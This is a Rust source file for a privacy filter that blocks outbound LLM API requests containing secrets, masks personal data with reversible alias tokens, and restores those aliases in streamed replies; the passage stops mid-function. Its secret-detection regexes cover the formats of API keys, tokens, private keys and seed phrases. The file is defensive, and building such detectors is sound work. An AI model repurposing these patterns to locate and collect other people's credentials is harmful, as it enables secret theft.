use std::borrow::Cow;
use std::collections::{BTreeMap, HashMap, HashSet};
use std::sync::OnceLock;

use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use thiserror::Error;

use crate::neural_pii::{NeuralDetectionError, NeuralSpan, NeuralSpanDetector};

macro_rules! static_regex {
    ($name:ident, $pat:expr) => {
        fn $name() -> &'static Regex {
            static RE: OnceLock<Regex> = OnceLock::new();
            RE.get_or_init(|| Regex::new($pat).unwrap())
        }
    };
}

/// Policy governing outbound cloud behavior when Neural PII is enabled and unavailable.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize, Default)]
pub enum NeuralPIIFailurePolicy {
    #[default]
    #[serde(rename = "block")]
    Block,
    #[serde(rename = "allow_degraded_regex_only")]
    AllowDegradedRegexOnly,
}

/// Configuration snapshot for `CloakDoor`'s pre-send Privacy Shield.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PrivacyShieldPolicy {
    pub block_secrets: bool,
    pub mask_entities: bool,
    pub neural_pii: bool,
    pub neural_pii_failure_policy: NeuralPIIFailurePolicy,
    pub private_terms: Vec<String>,
}

impl Default for PrivacyShieldPolicy {
    fn default() -> Self {
        Self {
            block_secrets: true,
            mask_entities: true,
            neural_pii: false,
            neural_pii_failure_policy: NeuralPIIFailurePolicy::Block,
            private_terms: Vec::new(),
        }
    }
}

impl PrivacyShieldPolicy {
    pub fn disabled() -> Self {
        Self { block_secrets: false, mask_entities: false, ..Self::default() }
    }

    pub fn is_active(&self) -> bool {
        self.block_secrets || self.mask_entities
    }

    /// Parses comma-, semicolon-, or newline-separated private terms, trimming whitespace
    /// and dropping empty or single-character noise while preserving user order.
    pub fn parse_private_terms(raw: &str) -> Vec<String> {
        let mut seen = HashSet::new();
        raw.split([',', '\n', '\r', ';'])
            .map(str::trim)
            .filter(|t| t.chars().count() >= 2 && seen.insert(t.to_lowercase()))
            .map(str::to_string)
            .collect()
    }
}

/// A deterministic pre-send secret tripwire match. Structurally never retains raw secret values.
#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub struct SecretFinding {
    pub kind: String,
}

impl SecretFinding {
    pub fn new(kind: impl Into<String>) -> Self {
        Self { kind: kind.into() }
    }
}

#[derive(Debug, Error, Clone, PartialEq, Eq)]
pub enum PrivacyShieldError {
    #[error("{message}")]
    SecretBlocked { kinds: Vec<String>, message: String },
    #[error("{message}")]
    NeuralPiiUnavailable { reason: String, message: String },
    #[error("{0}")]
    InvalidJson(String),
    #[error("{0}")]
    EncodeFailed(String),
}

/// Result of applying `PrivacyShield` to an outbound OpenAI JSON request.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RequestProtection {
    pub data: Vec<u8>,
    pub masked_count: usize,
    pub degraded_privacy_reason: Option<String>,
}

/// Conversation/app-local reversible alias map kept strictly in memory.
#[derive(Debug, Clone, Default)]
pub struct RedactionMap {
    forward: HashMap<String, String>,
    reverse: BTreeMap<String, String>,
    counters: HashMap<String, usize>,
}

struct EntityRule {
    kind: &'static str,
    case_insensitive: bool,
    may_match: fn(&str) -> bool,
    regex: fn() -> &'static Regex,
    accept: fn(&str, usize, usize, &str) -> bool,
}

const ENTITY_RULES: &[EntityRule] = &[
    EntityRule {
        kind: "PATH",
        case_insensitive: false,
        may_match: |s| s.contains("/Users/") || s.contains("/home/"),
        regex: unix_home_path_regex,
        accept: |s, start, _, val| !is_alias_token(val) && !prev_byte_matches(s, start, is_ascii_word_byte),
    },
    EntityRule {
        kind: "PATH",
        case_insensitive: false,
        may_match: |s| [":\\Users\\", ":/Users/", ":\\users\\", ":/users/"].iter().any(|p| s.contains(p)),
        regex: windows_home_path_regex,
        accept: |s, start, _, val| !is_alias_token(val) && !prev_byte_matches(s, start, is_ascii_word_byte),
    },
    EntityRule {
        kind: "EMAIL",
        case_insensitive: true,
        may_match: |s| s.as_bytes().contains(&b'@'),
        regex: email_regex,
        accept: |s, start, end, val| {
            !is_alias_token(val)
                && !prev_byte_matches(s, start, is_email_local_byte)
                && !next_byte_matches(s, end, is_email_trail_byte)
                && !s.get(end..).is_some_and(|rest| {
                    rest.starts_with('.')
                        && rest.as_bytes().get(1).is_some_and(|&b| b.is_ascii_alphanumeric() || b == b'-')
                })
        },
    },
    EntityRule {
        kind: "ETH",
        case_insensitive: true,
        may_match: |s| s.contains("0x") || s.contains("0X"),
        regex: eth_address_regex,
        accept: |s, start, end, val| {
            !is_alias_token(val)
                && !prev_byte_matches(s, start, |b| b.is_ascii_hexdigit())
                && !next_byte_matches(s, end, |b| b.is_ascii_hexdigit())
        },
    },
    EntityRule {
        kind: "ENS",
        case_insensitive: true,
        may_match: |s| contains_ascii_case_insensitive(s, ".eth"),
        regex: ens_regex,
        accept: |s, start, end, val| {
            !is_alias_token(val)
                && !prev_byte_matches(s, start, is_ens_prev_byte)
                && !next_byte_matches(s, end, is_ens_next_byte)
        },
    },
    EntityRule {
        kind: "IP",
        case_insensitive: true,
        may_match: has_digit_dot_digit,
        regex: ipv4_regex,
        accept: |s, start, end, val| {
            !is_alias_token(val)
                && val != "127.0.0.1"
                && val != "0.0.0.0"
                && !val.starts_with("127.")
                && !prev_byte_matches(s, start, |b| b.is_ascii_digit() || b == b'.')
                && !next_byte_matches(s, end, |b| b.is_ascii_digit() || b == b'.')
        },
    },
];

impl RedactionMap {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn is_empty(&self) -> bool {
        self.reverse.is_empty()
    }

    pub fn len(&self) -> usize {
        self.reverse.len()
    }

    pub fn aliases(&self) -> &BTreeMap<String, String> {
        &self.reverse
    }

    pub fn mask(&mut self, text: &str, private_terms: &[String]) -> (String, usize) {
        self.mask_inner(text, private_terms, None)
            .expect("regex-only masking cannot fail")
    }

    pub fn mask_with_neural(
        &mut self,
        text: &str,
        private_terms: &[String],
        neural: Option<&dyn NeuralSpanDetector>,
    ) -> Result<(String, usize), NeuralDetectionError> {
        self.mask_inner(text, private_terms, neural)
    }

    fn mask_inner(
        &mut self,
        text: &str,
        private_terms: &[String],
        neural: Option<&dyn NeuralSpanDetector>,
    ) -> Result<(String, usize), NeuralDetectionError> {
        if text.is_empty() {
            return Ok((String::new(), 0));
        }
        let mut working = self.clone();
        working.reserve_existing_aliases(text);
        let mut current = text.to_string();
        let mut total = 0usize;

        for rule in ENTITY_RULES {
            if (rule.may_match)(&current) {
                let (updated, count) = replace_non_alias_matches(&current, (rule.regex)(), |s, start, end, val| {
                    (rule.accept)(s, start, end, val)
                        .then(|| Cow::Owned(working.alias(val, rule.kind, rule.case_insensitive, None)))
                });
                current = updated;
                total += count;
            }
        }
        if !private_terms.is_empty() {
            let (updated, count) = working.replace_private_terms(&current, private_terms);
            current = updated;
            total += count;
        }
        if let Some(detector) = neural {
            let spans = detector.detect_spans(&current)?;
            if !spans.is_empty() {
                let (updated, count) = working.replace_neural_spans(&current, &spans);
                current = updated;
                total += count;
            }
        }
        if !working.reverse.is_empty() {
            let (reapplied, count) = working.reapply_known_aliases(&current, false);
            current = reapplied;
            total += count;
        }

        *self = working;
        Ok((current, total))
    }

    fn replace_neural_spans(&mut self, text: &str, spans: &[NeuralSpan]) -> (String, usize) {
        let alias_ranges = find_alias_ranges(text);
        let mut sorted: Vec<&NeuralSpan> = spans
            .iter()
            .filter(|s| {
                s.range.start < s.range.end
                    && s.range.end <= text.len()
                    && text.is_char_boundary(s.range.start)
                    && text.is_char_boundary(s.range.end)
            })
            .collect();
        sorted.sort_by_key(|s| (s.range.start, std::cmp::Reverse(s.range.end)));

        let (mut out, mut copied_up_to, mut alias_idx, mut count) = (String::new(), 0, 0, 0);
        for span in sorted {
            let (start, end) = (span.range.start, span.range.end);
            if start < copied_up_to || overlaps_sorted_ranges(start, end, &alias_ranges, &mut alias_idx) {
                continue;
            }
            let val = &text[start..end];
            if val.chars().count() < 2 || is_alias_token(val) {
                continue;
            }
            if count == 0 {
                out.reserve(text.len());
            }
            out.push_str(&text[copied_up_to..start]);
            out.push_str(&self.alias(val, span.kind, true, None));
            copied_up_to = end;
            count += 1;
        }
        if count == 0 {
            return (text.to_string(), 0);
        }
        out.push_str(&text[copied_up_to..]);
        (out, count)
    }

    /// Non-mutating pass that replaces ONLY values already recorded in this `RedactionMap`.
    pub fn apply_existing_aliases(&self, text: &str) -> String {
        if text.is_empty() || self.reverse.is_empty() {
            return text.to_string();
        }
        self.reapply_known_aliases(text, true).0
    }

    pub fn restore(&self, text: &str) -> String {
        self.restore_counting(text).0
    }

    /// Restores known aliases in `text` and reports how many placeholder occurrences were restored.
    pub fn restore_counting(&self, text: &str) -> (String, usize) {
        if self.reverse.is_empty() || text.is_empty() {
            return (text.to_string(), 0);
        }
        let bytes = text.as_bytes();
        let (mut out, mut copied_up_to, mut restored, mut cursor) = (String::new(), 0, 0, 0);
        while let Some(rel) = bytes[cursor..].iter().position(|&b| b == b'[') {
            let open = cursor + rel;
            if let Some(close) = scan_alias_close(bytes, open)
                && let Some(original) = self.reverse.get(&text[open..=close])
            {
                if restored == 0 {
                    out.reserve(text.len() + 64);
                }
                out.push_str(&text[copied_up_to..open]);
                out.push_str(original);
                copied_up_to = close + 1;
                cursor = copied_up_to;
                restored += 1;
                continue;
            }
            cursor = open + 1;
        }
        if restored == 0 {
            return (text.to_string(), 0);
        }
        out.push_str(&text[copied_up_to..]);
        (out, restored)
    }

    pub fn is_alias_prefix(&self, candidate: &str) -> bool {
        candidate.starts_with('[')
            && !self.reverse.is_empty()
            && candidate.len() <= 28
            && self
                .reverse
                .keys()
                .any(|alias| alias.starts_with(candidate) && candidate.len() < alias.len())
    }

    fn reserve_existing_aliases(&mut self, text: &str) {
        let bytes = text.as_bytes();
        let mut cursor = 0usize;
        while let Some(rel) = bytes[cursor..].iter().position(|&b| b == b'[') {
            let open = cursor + rel;
            if let Some(close) = scan_alias_close(bytes, open) {
                let token = &text[open..=close];
                let inner = &text[open + 1..close];
                if let Some((kind, num)) = inner.split_once('_')
                    && !kind.is_empty()
                    && kind.bytes().all(|b| b.is_ascii_uppercase())
                    && !num.is_empty()
                    && num.bytes().all(|b| b.is_ascii_digit())
                    && let Ok(n) = num.parse::<usize>()
                    && n > 0
                    && !self.reverse.contains_key(token)
                {
                    let entry = self.counters.entry(kind.to_string()).or_insert(0);
                    *entry = (*entry).max(n);
                }
                cursor = close + 1;
            } else {
                cursor = open + 1;
            }
        }
    }

    fn alias(
        &mut self,
        original: &str,
        kind: &str,
        case_insensitive_key: bool,
        canonical_original: Option<&str>,
    ) -> String {
        let lookup_key = if case_insensitive_key {
            format!("{kind}:{}", original.to_lowercase())
        } else {
            format!("{kind}:{original}")
        };
        if let Some(existing) = self.forward.get(&lookup_key) {
            return existing.clone();
        }
        let mut next = self.counters.get(kind).copied().unwrap_or(0) + 1;
        let mut token = format!("[{kind}_{next}]");
        while self.reverse.contains_key(&token) {
            next += 1;
            token = format!("[{kind}_{next}]");
        }
        self.counters.insert(kind.to_string(), next);
        self.forward.insert(lookup_key, token.clone());
        self.reverse
            .insert(token.clone(), canonical_original.unwrap_or(original).to_string());
        token
    }

    fn replace_private_terms(&mut self, text: &str, private_terms: &[String]) -> (String, usize) {
        let mut canonical_by_lower = HashMap::new();
        let mut cleaned = Vec::new();
        for raw in private_terms {
            let trimmed = raw.trim();
            if trimmed.chars().count() >= 2 {
                canonical_by_lower.entry(trimmed.to_lowercase()).or_insert_with(|| {
                    cleaned.push(trimmed.to_string());
                    trimmed.to_string()
                });
            }
        }
        cleaned.sort_by_key(|b| std::cmp::Reverse(b.len()));
        let Some(combined) = build_combined_terms_regex(&cleaned, true) else {
            return (text.to_string(), 0);
        };
        replace_non_alias_matches(text, &combined, |s, start, end, val| {
            if is_alias_token(val) || !term_word_boundaries_ok(s, start, end, val) {
                return None;
            }
            let canonical = canonical_by_lower.get(&val.to_lowercase()).map(String::as_str);
            Some(Cow::Owned(self.alias(val, "ENTITY", true, canonical)))
        })
    }

    fn reapply_known_aliases(&self, text: &str, include_structured: bool) -> (String, usize) {
        if self.reverse.is_empty() {
            return (text.to_string(), 0);
        }
        const STRUCTURED: [&str; 5] = ["[PATH_", "[EMAIL_", "[ETH_", "[ENS_", "[IP_"];
        let (mut path_terms, mut path_map) = (Vec::new(), HashMap::new());
        let (mut ci_terms, mut ci_map) = (Vec::new(), HashMap::new());

        for (alias_token, original) in &self.reverse {
            if original.chars().count() < 2
                || is_alias_token(original)
                || (!include_structured && STRUCTURED.iter().any(|p| alias_token.starts_with(p)))
            {
                continue;
            }
            if alias_token.starts_with("[PATH_") {
                if path_map.entry(original.clone()).or_insert_with(|| {
                    path_terms.push(original.clone());
                    alias_token.clone()
                }) == alias_token
                {}
            } else {
                ci_map.entry(original.to_lowercase()).or_insert_with(|| {
                    ci_terms.push(original.clone());
                    alias_token.clone()
                });
            }
        }

        let apply_terms = |text: &str, terms: &mut Vec<String>, map: &HashMap<String, String>, ci: bool| -> (String, usize) {
            if terms.is_empty() { return (text.to_string(), 0); }
            terms.sort_by_key(|b| std::cmp::Reverse(b.len()));
            let Some(regex) = build_combined_terms_regex(terms, ci) else { return (text.to_string(), 0); };
            replace_non_alias_matches(text, &regex, |s, st, en, val| {
                term_word_boundaries_ok(s, st, en, val)
                    .then(|| (if ci { map.get(&val.to_lowercase()) } else { map.get(val) }).map(|a| Cow::Borrowed(a.as_str())))
                    .flatten()
            })
        };
        let (mut current, mut total) = (text.to_string(), 0usize);
        if !path_terms.is_empty() && (current.contains('/') || current.contains('\\')) {
            let (u, c) = apply_terms(&current, &mut path_terms, &path_map, false);
            current = u;
            total += c;
        }
        if !ci_terms.is_empty() {
            let (u, c) = apply_terms(&current, &mut ci_terms, &ci_map, true);
            current = u;
            total += c;
        }
        (current, total)
    }
}

/// Chunk-boundary-safe incremental alias restorer for streamed assistant responses.
#[derive(Debug, Clone)]
pub struct StreamingUnscrubber {
    map: RedactionMap,
    pending: String,
}

impl StreamingUnscrubber {
    pub fn new(map: RedactionMap) -> Self {
        Self { map, pending: String::new() }
    }

    pub fn push(&mut self, chunk: &str) -> String {
        if chunk.is_empty() {
            return String::new();
        }
        self.pending.push_str(chunk);
        if self.map.is_empty() {
            return std::mem::take(&mut self.pending);
        }
        if let Some(idx) = self.pending.rfind('[') {
            let tail = &self.pending[idx..];
            if self.map.is_alias_prefix(tail) {
                let prefix = &self.pending[..idx];
                let restored = if prefix.is_empty() { String::new() } else { self.map.restore(prefix) };
                self.pending = tail.to_string();
                return restored;
            }
        }
        let out = self.map.restore(&self.pending);
        self.pending.clear();
        out
    }

    pub fn finish(&mut self) -> String {
        if self.pending.is_empty() {
            return String::new();
        }
        let out = self.map.restore(&self.pending);
        self.pending.clear();
        out
    }
}

/// Deterministic pre-send Secret Tripwire and Reversible Alias Shield for `CloakDoor`.
pub struct PrivacyShield;

impl PrivacyShield {
    pub fn strip_invisible_smuggling_chars(text: &str) -> Cow<'_, str> {
        if text.is_ascii() || !text.chars().any(is_invisible_smuggling_char) {
            return Cow::Borrowed(text);
        }
        Cow::Owned(text.chars().filter(|&c| !is_invisible_smuggling_char(c)).collect())
    }

    pub fn detect_secrets(text: &str) -> Vec<SecretFinding> {
        if text.len() < 12 {
            return Vec::new();
        }
        let scan_text = Self::strip_invisible_smuggling_chars(text);
        if scan_text.len() < 12 {
            return Vec::new();
        }
        let mut seen = HashSet::new();
        let mut findings = Vec::new();
        for rule in secret_rules() {
            if (rule.may_match)(&scan_text)
                && !collect_rule_spans(rule, &scan_text, true).is_empty()
                && seen.insert(rule.kind)
            {
                findings.push(SecretFinding::new(rule.kind));
            }
        }
        if (scan_text.as_bytes().contains(&b'=') || scan_text.as_bytes().contains(&b':'))
            && has_env_secret_hint(&scan_text)
            && find_env_secret_spans(&scan_text).next().is_some()
            && seen.insert("Env Secret")
        {
            findings.push(SecretFinding::new("Env Secret"));
        }
        findings
    }

    pub fn scrub_secrets(text: &str) -> (String, usize) {
        if text.len() < 12 {
            return (text.to_string(), 0);
        }
        let mut current = Self::strip_invisible_smuggling_chars(text).into_owned();
        let mut total = 0usize;
        for rule in secret_rules() {
            if (rule.may_match)(&current) {
                let spans = collect_rule_spans(rule, &current, false);
                if !spans.is_empty() {
                    current = replace_spans_with_placeholder(&current, &spans, "[REDACTED_SECRET]");
                    total += spans.len();
                }
            }
        }
        if current.as_bytes().contains(&b'=') || current.as_bytes().contains(&b':') {
            let spans: Vec<_> = find_env_secret_spans(&current).collect();
            if !spans.is_empty() {
                current = replace_spans_with_placeholder(&current, &spans, "[REDACTED_SECRET]");
                total += spans.len();
            }
        }
        if total > 0 { (current, total) } else { (text.to_string(), 0) }
    }

    pub fn scan_request_json_for_secrets(body: &[u8]) -> Vec<SecretFinding> {
        let (mut seen, mut all) = (HashSet::new(), Vec::new());
        if scan_json_stream_for_secrets(body, &mut seen, &mut all).is_err() {
            return Self::detect_secrets(&String::from_utf8_lossy(body));
        }
        all
    }

    pub fn secret_blocked_message(kinds: &[String]) -> String {
        format!(
            "Blocked before sending: detected {} in outbound request. Nothing sent. Remove the secret and retry.",
            kinds.join(", ")
        )
    }

    pub fn scrub_secrets_in_request_json(body: &[u8]) -> Option<(Vec<u8>, usize)> {
        let mut root = serde_json::from_slice::<Value>(body).ok()?;
        let mut total = 0usize;
        scrub_secrets_in_value(&mut root, &mut total);
        if total == 0 {
            return None;
        }
        let updated = serde_json::to_vec(&root).ok()?;
        Self::scan_request_json_for_secrets(&updated)
            .is_empty()
            .then_some((updated, total))
    }

    pub fn protect_request_json(
        body: &[u8],
        map: &mut RedactionMap,
        policy: &PrivacyShieldPolicy,
    ) -> Result<RequestProtection, PrivacyShieldError> {
        Self::protect_request_json_with_neural(body, map, policy, None)
    }

    pub fn protect_request_json_with_neural(
        body: &[u8],
        map: &mut RedactionMap,
        policy: &PrivacyShieldPolicy,
        neural_detector: Option<&dyn NeuralSpanDetector>,
    ) -> Result<RequestProtection, PrivacyShieldError> {
        let passthrough = |degraded_privacy_reason| RequestProtection {
            data: body.to_vec(),
            masked_count: 0,
            degraded_privacy_reason,
        };
        if !policy.is_active() {
            return Ok(passthrough(None));
        }

        let block_if_secrets = |findings: Vec<SecretFinding>| -> Result<(), PrivacyShieldError> {
            if findings.is_empty() {
                return Ok(());
            }
            let kinds: Vec<String> = findings.into_iter().map(|f| f.kind).collect();
            Err(PrivacyShieldError::SecretBlocked {
                message: Self::secret_blocked_message(&kinds),
                kinds,
            })
        };

        if policy.block_secrets {
            let (mut seen, mut findings) = (HashSet::new(), Vec::new());
            if scan_json_stream_for_secrets(body, &mut seen, &mut findings).is_err() {
                for f in Self::detect_secrets(&String::from_utf8_lossy(body)) {
                    if seen.insert(f.kind.clone()) {
                        findings.push(f);
                    }
                }
            }
            block_if_secrets(findings)?;
        }

        let mut root = match serde_json::from_slice::<Value>(body) {
            Ok(Value::Object(obj)) => obj,
            _ => {
                return Err(PrivacyShieldError::InvalidJson(
                    "Blocked before sending: outbound request JSON could not be parsed safely by Privacy Shield.".into(),
                ));
            }
        };

        if policy.block_secrets {
            let (mut seen, mut findings) = (HashSet::new(), Vec::new());
            for (k, val) in &root {
                collect_secrets_in_str(k, &mut seen, &mut findings);
                collect_secrets_in_value(val, &mut seen, &mut findings);
            }
            block_if_secrets(findings)?;
        }
        if !policy.mask_entities {
            return Ok(passthrough(None));
        }

        let mut neural_ctx =
            NeuralMaskContext::new(policy.neural_pii, policy.neural_pii_failure_policy, neural_detector)?;
        let mut working_map = map.clone();
        let mut total_masked = 0usize;

        if let Some(Value::Array(messages)) = root.get_mut("messages") {
            for obj in messages.iter_mut().filter_map(Value::as_object_mut) {
                total_masked += mask_message(obj, &mut working_map, &policy.private_terms, &mut neural_ctx)?;
            }
        }
        if let Some(Value::Array(tools)) = root.get_mut("tools") {
            for obj in tools.iter_mut().filter_map(Value::as_object_mut) {
                total_masked += mask_tool_definition(obj, &mut working_map, &policy.private_terms);
            }
        }
        if let Some(Value::Array(functions)) = root.get_mut("functions") {
            for obj in functions.iter_mut().filter_map(Value::as_object_mut) {
                total_masked += mask_function_spec(obj, &mut working_map, &policy.private_terms);
            }
        }
        for top_key in ["system", "instructions"] {
            if let Some(val) = root.get_mut(top_key) {
                total_masked += mask_text_or_parts(val, false, &mut working_map, &policy.private_terms, &mut neural_ctx)?;
            }
        }
        if let Some(input_val) = root.get_mut("input") {
            total_masked += mask_responses_input(input_val, &mut working_map, &policy.private_terms, &mut neural_ctx)?;
        }
        if let Some(metadata) = root.get_mut("metadata") {
            total_masked += mask_value_strings_recursively(metadata, &mut working_map, &policy.private_terms);
        }

        let degraded_privacy_reason = neural_ctx.degraded_reason;
        *map = working_map;
        if total_masked == 0 {
            return Ok(passthrough(degraded_privacy_reason));
        }
        let encoded = serde_json::to_vec(&Value::Object(root)).map_err(|_| {
            PrivacyShieldError::EncodeFailed(
                "Blocked before sending: Privacy Shield could not re-encode the masked request.".into(),
            )
        })?;
        Ok(RequestProtection { data: encoded, masked_count: total_masked, degraded_privacy_reason })
    }

    /// Restores aliases ONLY inside human-facing assistant text (`content`, `reasoning_content`,
    /// `reasoning`), structurally NEVER inside `tool_calls` or `function_call` arguments.
    pub fn restore_completion_json(completion: &[u8], map: &RedactionMap) -> (Vec<u8>, usize) {
        if map.is_empty() {
            return (completion.to_vec(), 0);
        }
        let Ok(mut root) = serde_json::from_slice::<Value>(completion) else {
            return (completion.to_vec(), 0);
        };
        let Some(choices) = root.get_mut("choices").and_then(Value::as_array_mut) else {
            return (completion.to_vec(), 0);
        };

        let mut changed = 0usize;
        for message in choices
            .iter_mut()
            .filter_map(|c| c.get_mut("message").and_then(Value::as_object_mut))
        {
            match message.get_mut("content") {
                Some(Value::String(text)) => changed += restore_in_place(text, map),
                Some(Value::Array(parts)) => {
                    for part in parts.iter_mut() {
                        if let Some(Value::String(text)) =
                            part.as_object_mut().and_then(|o| o.get_mut("text"))
                        {
                            changed += restore_in_place(text, map);
                        }
                    }
                }
                _ => {}
            }
            for key in ["reasoning_content", "reasoning"] {
                if let Some(Value::String(text)) = message.get_mut(key) {
                    changed += restore_in_place(text, map);
                }
            }
        }
        if changed == 0 {
            return (completion.to_vec(), 0);
        }
        serde_json::to_vec(&root).map_or_else(|_| (completion.to_vec(), 0), |b| (b, changed))
    }
}

// --- Secret Rules & Helpers ---

struct SecretRule {
    kind: &'static str,
    regex: Regex,
    may_match: fn(&str) -> bool,
    filter: RuleFilter,
}

#[derive(Clone, Copy)]
enum RuleFilter {
    None,
    ExcludeAnthropicPrefix,
    BearerPlaceholderCheck,
}

type SecretRuleSpec = (&'static str, &'static str, fn(&str) -> bool, RuleFilter);
const SECRET_RULE_SPECS: &[SecretRuleSpec] = &[
    ("Private Key (PEM)", r"-----BEGIN [A-Z0-9 ]*PRIVATE KEY(?: BLOCK)?-----", |s| s.contains("PRIVATE KEY"), RuleFilter::None),
    ("AWS Access Key", r"\b(?:AKIA|ASIA)[0-9A-Z]{16}\b", |s| s.contains("AKIA") || s.contains("ASIA"), RuleFilter::None),
    ("Anthropic API Key", r"\bsk-ant-[A-Za-z0-9_-]{20,}\b", |s| s.contains("sk-ant-"), RuleFilter::None),
    ("OpenAI API Key", r"\bsk-(?:proj-|svcacct-|live-)?[A-Za-z0-9_-]{20,}\b", |s| s.contains("sk-"), RuleFilter::ExcludeAnthropicPrefix),
    ("GitHub Token", r"\b(?:(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{22,})\b", |s| ["ghp_", "gho_", "ghu_", "ghs_", "ghr_", "github_pat_"].iter().any(|p| s.contains(p)), RuleFilter::None),
    ("Stripe Live Key", r"\b(?:sk|rk)_live_[A-Za-z0-9]{16,}\b", |s| s.contains("_live_"), RuleFilter::None),
    ("Slack Token", r"\bxox[baprs]-[A-Za-z0-9-]{10,}\b", |s| s.contains("xox"), RuleFilter::None),
    ("JWT", r"\beyJ[A-Za-z0-9_-]{8,}\.e[wy][A-Za-z0-9_-]{6,}\.[A-Za-z0-9_-]{8,}\b", |s| s.contains("eyJ"), RuleFilter::None),
    ("Bearer Token", r#"(?i)authorization["']?[ \t]*[:=][ \t]*["']?bearer[ \t]+([A-Za-z0-9._~+/=-]{20,})"#, |s| contains_ascii_case_insensitive(s, "bearer"), RuleFilter::BearerPlaceholderCheck),
    ("Seed Phrase", r#"(?i)(?:mnemonic|seed[_ -]?phrase|recovery[_ -]?phrase)["']?[ \t]*[:=][ \t]*\|?[ \t]*\n?[ \t]*["']?[a-z]{3,12}(?:[ \t]+[a-z]{3,12}){11,23}\b"#, |s| contains_ascii_case_insensitive(s, "mnemonic") || contains_ascii_case_insensitive(s, "phrase"), RuleFilter::None),
    ("Wallet Private Key", r#"(?i)(?:private[_ -]?key|privkey|wallet[_ -]?key|eth[_ -]?key|signer[_ -]?key)["']?[ \t]*[:=\s][ \t]*\|?[ \t]*\n?[ \t]*["']?(?:0x)?[0-9a-f]{64}\b"#, |s| contains_ascii_case_insensitive(s, "key"), RuleFilter::None),
];

fn secret_rules() -> &'static [SecretRule] {
    static RULES: OnceLock<Vec<SecretRule>> = OnceLock::new();
    RULES.get_or_init(|| {
        SECRET_RULE_SPECS
            .iter()
            .map(|&(kind, pat, may_match, filter)| SecretRule {
                kind,
                regex: Regex::new(pat).unwrap(),
                may_match,
                filter,
            })
            .collect()
    })
}

static_regex!(
    env_secret_regex,
    r#"(?i)\b[A-Z0-9_]{0,80}(?:API_KEY|SECRET_KEY|SECRET_ACCESS_KEY|PRIVATE_KEY|ACCESS_TOKEN|AUTH_TOKEN|API_TOKEN|CLIENT_SECRET|WEBHOOK_SECRET|JWT_SECRET|DATABASE_URL|MONGODB_URI|REDIS_URL|PASSWORD|MNEMONIC|SEED_PHRASE)["']?[ \t]*[:=][ \t]*\|?[ \t]*\n?[ \t]*["']?([^\s"'`,;)]{12,})"#
);
static_regex!(
    placeholder_prefix_regex,
    r"^(?:\[REDACTED_SECRET\]|\[[A-Z]+_\d+\]|<[^>]+>|\$\{?[A-Za-z0-9_]+\}?|(?i:cloak-[0-9a-f]{64}(?:\b|$)))"
);

fn has_env_secret_hint(text: &str) -> bool {
    const UNDERSCORE_HINTS: [&str; 14] = [
        "api_key", "secret_key", "secret_access_key", "private_key", "access_token",
        "auth_token", "api_token", "client_secret", "webhook_secret", "jwt_secret",
        "database_url", "mongodb_uri", "redis_url", "seed_phrase",
    ];
    (text.as_bytes().contains(&b'_')
        && UNDERSCORE_HINTS.iter().any(|h| contains_ascii_case_insensitive(text, h)))
        || ["password", "mnemonic"].iter().any(|h| contains_ascii_case_insensitive(text, h))
}

fn is_placeholder_value(val: &str, exclude_literal_token: bool) -> bool {
    if placeholder_prefix_regex().is_match(val) {
        return true;
    }
    let lower = val.to_ascii_lowercase();
    if ["your_", "your-", "changeme", "example", "placeholder", "xxx", "redacted"]
        .iter()
        .any(|p| lower.starts_with(p))
    {
        return true;
    }
    exclude_literal_token
        && (lower == "token"
            || (lower.starts_with("token")
                && lower.as_bytes().get(5).is_some_and(|&b| !is_ascii_word_byte(b))))
}

fn collect_rule_spans(rule: &SecretRule, text: &str, stop_at_first: bool) -> Vec<(usize, usize)> {
    let mut out = Vec::new();
    match rule.filter {
        RuleFilter::None | RuleFilter::ExcludeAnthropicPrefix => {
            for m in rule.regex.find_iter(text) {
                if matches!(rule.filter, RuleFilter::ExcludeAnthropicPrefix)
                    && m.as_str().starts_with("sk-ant-")
                {
                    continue;
                }
                out.push((m.start(), m.end()));
                if stop_at_first {
                    break;
                }
            }
        }
        RuleFilter::BearerPlaceholderCheck => {
            for caps in rule.regex.captures_iter(text) {
                if let (Some(full), Some(tok)) = (caps.get(0), caps.get(1))
                    && !is_placeholder_value(tok.as_str(), true)
                {
                    out.push((full.start(), full.end()));
                    if stop_at_first {
                        break;
                    }
                }
            }
        }
    }
    out
}

fn find_env_secret_spans<'a>(text: &'a str) -> impl Iterator<Item = (usize, usize)> + 'a {
    env_secret_regex().captures_iter(text).filter_map(|caps| {
        let (full, val) = (caps.get(0)?, caps.get(1)?);
        (!is_placeholder_value(val.as_str(), false)).then_some((full.start(), full.end()))
    })
}

fn replace_spans_with_placeholder(text: &str, spans: &[(usize, usize)], placeholder: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut cursor = 0usize;
    for &(start, end) in spans {
        if start < cursor || end > text.len() {
            continue;
        }
        out.push_str(&text[cursor..start]);
        out.push_str(placeholder);
        cursor = end;
    }
    out.push_str(&text[cursor..]);
    out
}

fn is_invisible_smuggling_char(c: char) -> bool {
    matches!(
        c as u32,
        0x00AD
            | 0x034F
            | 0x061C
            | 0x180E
            | 0x200B..=0x200F
            | 0x202A..=0x202E
            | 0x2060..=0x206F
            | 0xFE00..=0xFE0F
            | 0xFEFF
            | 0xE0000..=0xE007F
            | 0xE0100..=0xE01EF
    )
}

fn is_binary_media_base64_data_uri(value: &str) -> bool {
    const MEDIA_PREFIXES: [&str; 5] = [
        "data:image/", "data:audio/", "data:video/",
        "data:application/pdf", "data:application/octet-stream",
    ];
    if !MEDIA_PREFIXES.iter().any(|p| value.starts_with(p)) {
        return false;
    }
    let mut header_end = value.len().min(64);
    while header_end > 0 && !value.is_char_boundary(header_end) {
        header_end -= 1;
    }
    let Some(marker) = value[..header_end].find(";base64,") else {
        return false;
    };
    let after = &value[marker + ";base64,".len()..];
    !after.is_empty()
        && after
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'\n' | b'\r'))
}

fn collect_secrets_in_str(s: &str, seen: &mut HashSet<String>, findings: &mut Vec<SecretFinding>) {
    for f in PrivacyShield::detect_secrets(s) {
